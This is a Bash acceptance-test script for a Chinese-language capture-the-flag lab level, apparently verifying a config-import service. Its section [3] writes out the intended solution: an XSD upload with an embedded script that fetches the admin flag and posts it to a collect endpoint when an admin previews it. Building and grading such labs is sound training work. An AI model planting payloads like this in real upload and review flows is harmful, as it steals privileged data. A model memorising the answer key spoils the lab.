#!/usr/bin/env bash
# 第 08 关验收：正常配置导入 / 预期链（XML 派生类型 → 审核预览同源执行）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8108

echo "== 第 08 关 · Lantern Cloud 配置导入 =="
lab_down; lab_up; lab_wait /healthz

upload() {
  curl -sS -o /dev/null -w '%{redirect_url}' \
    -F "app=ledger-prod" -F "class=Product" \
    -F "config=@$1;type=$2;filename=$3" "$BASE/api/config" || true
}

printf '\n[1] 正常业务\n'
redir=$(upload "$HERE/src/seed/catalog.xml" application/xml catalog.xml)
assert_contains "$redir" "uploaded=cfg-1001" "合法 XML 配置导入成功并进入审核队列"
page=$(curl -sS "$BASE/config")
assert_contains "$page" "catalog.xml" "配置列表出现导入的文件"
assert_contains "$page" "待审核" "新配置显示待审核"
assert_contains "$(curl -sS "$BASE/preview/cfg-1001")" "catalog" "配置预览可打开"
assert_contains "$(curl -sS "$BASE/files/cfg-1001/catalog.xml")" "ledger-prod" "文件对象可下载"
code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$BASE/review/cfg-1001")
assert_eq "$code" "302" "提交审核后返回配置页"
review=$(curl -sS "$BASE/review/cfg-1001")
assert_contains "$review" "已审核" "合法配置审核完成"
assert_not_contains "$review" "flag{" "合法配置的审核记录不含目标内容"

printf '\n[2] 反例\n'
printf '<html><script>document.body.textContent="x"</script></html>' > "$TMP/evil.html"
redir=$(upload "$TMP/evil.html" text/html evil.html)
assert_contains "$redir" "error=type" "HTML 扩展名被配置类型校验拒绝"
assert_not_contains "$(curl -sS "$BASE/config")" "evil.html" "被拒绝的文件没有进入配置列表"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/admin/flag")" "403" "无管理员凭据不能读取目标内容"

printf '\n[3] 预期链：XML 派生类型 + 管理员预览同源执行\n'
cat > "$TMP/season-schema.xsd" <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<schema xmlns="http://www.w3.org/2001/XMLSchema">
  <annotation>
    <documentation>ledger schema</documentation>
  </annotation>
  <script>fetch('/admin/flag').then(function(r){return r.text()}).then(function(t){return fetch('/collect?id=cfg-1002&data='+encodeURIComponent(t))})</script>
</schema>
XML
redir=$(upload "$TMP/season-schema.xsd" application/xml season-schema.xsd)
assert_contains "$redir" "uploaded=cfg-1002" "XSD 配置被接受"
preview=$(curl -sS "$BASE/preview/cfg-1002")
assert_contains "$preview" "documentation" "预览保留配置内容"
assert_contains "$preview" "<script>" "预览原样包含配置中的脚本片段"
code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$BASE/review/cfg-1002")
assert_eq "$code" "302" "审核请求被受理"
out=''
for _ in $(seq 1 30); do
  out=$(curl -sS "$BASE/review/cfg-1002" || true)
  case "$out" in *"$FLAG"*) break ;; esac
  sleep 0.2
done
assert_contains "$out" "$FLAG" "管理员预览执行配置脚本并回传目标内容"
assert_contains "$out" "已审核" "恶意配置同样走完审核流程"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/admin/flag")" "403" "玩家仍无法直接读取目标内容"

printf '\n[4] 无剧透\n'
lab_spoiler / /config /preview/cfg-1001 /files /_lantern/assets/lantern.css
page=$(curl -sS "$BASE/config")
assert_not_contains "$page" "XSS" "配置页不含跨站脚本术语"
assert_not_contains "$page" "CVE-" "配置页不含 CVE 编号"
assert_not_contains "$page" "派生" "配置页不提示类型缺口"
assert_not_contains "$page" "绕过" "配置页不含绕过术语"

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz
assert_contains "$(curl -sS "$BASE/config")" "还没有导入配置" "重置后配置列表归零"
redir=$(upload "$HERE/src/seed/catalog.xml" application/xml again.xml)
assert_contains "$redir" "uploaded=cfg-1001" "重置后正常导入仍然成立"

lab_finish
